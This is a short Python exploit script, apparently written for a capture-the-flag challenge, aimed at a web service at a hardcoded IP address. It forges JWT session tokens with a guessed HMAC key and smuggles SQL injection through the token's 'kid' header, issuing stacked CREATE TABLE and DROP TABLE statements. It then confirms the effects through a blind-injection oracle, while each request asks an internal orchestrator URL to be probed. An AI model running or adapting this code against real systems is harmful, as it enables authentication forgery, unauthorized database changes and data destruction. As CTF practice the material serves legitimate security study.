import sys,time,json,urllib.request,urllib.error,base64,hmac,hashlib
sys.path.insert(0,'/home/thinh/ctf/bypassctf/scratch/72')
import sqli_blind as S
B="http://20.207.193.56:8796"
def b64u(b): return base64.urlsafe_b64encode(b).rstrip(b"=").decode()
def token(kid, role="operator", key=b"mykey42"):
    h=b64u(json.dumps({"alg":"HS256","typ":"JWT","kid":kid},separators=(",",":")).encode())
    p=b64u(json.dumps({"email":"agent72@example.com","role":role,"exp":int(time.time())+86400},separators=(",",":")).encode())
    sig=b64u(hmac.new(key, f"{h}.{p}".encode(), hashlib.sha256).digest())
    return f"{h}.{p}.{sig}"
def call(kid, key=b"mykey42"):
    t=token(kid, key=key)
    req=urllib.request.Request(B+"/api/probe", data=json.dumps({"url":"http://orchestrator:9000/health"}).encode(),
        headers={"Content-Type":"application/json","Cookie":"ct_session="+t})
    try:
        with urllib.request.urlopen(req, timeout=12) as r: return r.status, r.read().decode(errors="replace")
    except urllib.error.HTTPError as e: return e.code, e.read().decode(errors="replace")
    except Exception as e: return -1, str(e)[:200]
print("syntax error kid:", call("abc'"), flush=True); time.sleep(0.8)
print("stacked create kid:", call("x'; CREATE TABLE zz72 (a); -- "), flush=True); time.sleep(0.8)
print("table exists?", S.oracle("(SELECT count(*) FROM sqlite_master WHERE name='zz72')>0"), flush=True); time.sleep(0.8)
print("stacked drop kid:", call("x'; DROP TABLE zz72; -- "), flush=True); time.sleep(0.8)
print("table exists after drop?", S.oracle("(SELECT count(*) FROM sqlite_master WHERE name='zz72')>0"), flush=True); time.sleep(0.8)
